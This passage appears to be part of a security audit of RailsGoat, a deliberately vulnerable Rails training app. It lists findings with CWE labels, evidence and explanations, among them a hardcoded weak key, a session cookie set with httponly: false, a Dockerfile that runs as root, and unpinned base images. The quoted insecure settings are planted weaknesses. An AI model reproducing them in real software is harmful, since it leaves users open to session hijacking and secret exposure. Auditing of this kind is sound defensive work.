    KEY = "123456789101112123456789101112123456789101112"
  end
```
- **Explanation**: A weak, publicly visible secret is hardcoded in the repository. Anyone with access to the source (including the public repo) knows the exact key, so any data encrypted/signed/authenticated with it (sessions, tokens, encrypted fields) can be forged or decrypted. The value is also trivially guessable (repeating digits) and is not rotated or environment-specific.

### [LOW] No key configured for production
- **File**: `config/initializers/key.rb:13-14`
- **CWE**: CWE-522 (Insufficiently Protected Credentials)
- **Evidence**:
```
if Rails.env.production?
  # Specify env variable/location/etc. to retrieve key from
```
- **Explanation**: In production the `KEY` constant is never assigned, so no secure secret is provisioned — the application relies on an undefined/missing secret rather than an environment-provided one. Any code referencing `KEY` will fail at runtime, and the absence of a production key management mechanism means the secret is effectively unprotected/unmanaged in the environment where it matters most.

## config/initializers/session_store.rb

### [HIGH] Session cookie set with `httponly: false`, exposing the session to client-side scripts
- **File**: `config/initializers/session_store.rb:4`
- **CWE**: CWE-522
- **Evidence**:
```
Railsgoat::Application.config.session_store :cookie_store, key: "_railsgoat_session", httponly: false
```
- **Explanation**: By explicitly disabling the `HttpOnly` flag, the `_railsgoat_session` cookie is readable via JavaScript (`document.cookie`). Any injected script — e.g., from an XSS vulnerability anywhere in the application — can exfiltrate the cookie and replay it to impersonate the victim (full session hijacking: account takeover, access to authenticated functionality). The cookie should be marked `httponly: true` (the Rails default) so it is never accessible to client-side code. Additionally, the cookie is not forced to be `Secure` (no `secure: true` here and no `force_ssl` context), so it can also be transmitted over plain HTTP.

## openshift-configs/Dockerfile

### [MEDIUM] Container runs as root (no USER directive)
- **File**: `openshift-configs/Dockerfile:1`
- **CWE**: CWE-250
- **Evidence**:
```
FROM ruby:2.6.5
...
RUN chgrp -R 0 /myapp \
  && chmod -R g+rwX /myapp
```
- **Explanation**: The image never drops privileges and the `ruby` base image defaults to the `root` user. Any process running in the container (including the app and any dependency code) executes as root, so a single application compromise yields root-level access inside the container and, combined with the broad `chmod -R g+rwX` and lack of a read-only filesystem, amplifies impact. An attacker who exploits the app (e.g., via a dependency or injection flaw) gains root in the container and can read/write files, modify the image contents, or pivot further.

### [MEDIUM] Build context copied wholesale into the image (`ADD .`)
- **File**: `openshift-configs/Dockerfile:8`
- **CWE**: CWE-200
- **Evidence**:
```
ADD . /myapp
```
- **Explanation**: `ADD .` copies the entire build context into the image. Unless a `.dockerignore` is present (none is shown), files intended for local development — `.env` files, credentials, private keys, `.git` history, CI tokens, and build artifacts — are baked into the image layers and become readable by anyone who pulls or has access to the image. This is a direct exposure of sensitive material.

### [LOW] End-of-life base image with known vulnerabilities
- **File**: `openshift-configs/Dockerfile:1`
- **CWE**: CWE-1104
- **Evidence**:
```
FROM ruby:2.6.5
```
- **Explanation**: Ruby 2.6.5 is long past end of life and the `ruby:2.6.5` base image carries known, unpatched CVEs (e.g., in Ruby, OpenSSL, and system libraries). The image is also not pinned by digest, so the tag can be re-pointed to different content. This leaves the container running an unsupported, vulnerable stack.

### [LOW] Mutable base image tag and unpinned system packages
- **File**: `openshift-configs/Dockerfile:1`
- **CWE**: CWE-1395
- **Evidence**:
```
FROM ruby:2.6.5
RUN apt-get update -qq && apt-get install -y build-essential libpq-dev nodejs
```
- **Explanation**: The base image is referenced by a mutable tag (not a digest) and system packages are installed without version pinning or checksum verification. A re-published `ruby:2.6.5` tag or a compromised/mirrored apt repository could silently inject different, unreviewed binaries into the image, weakening supply-chain integrity.
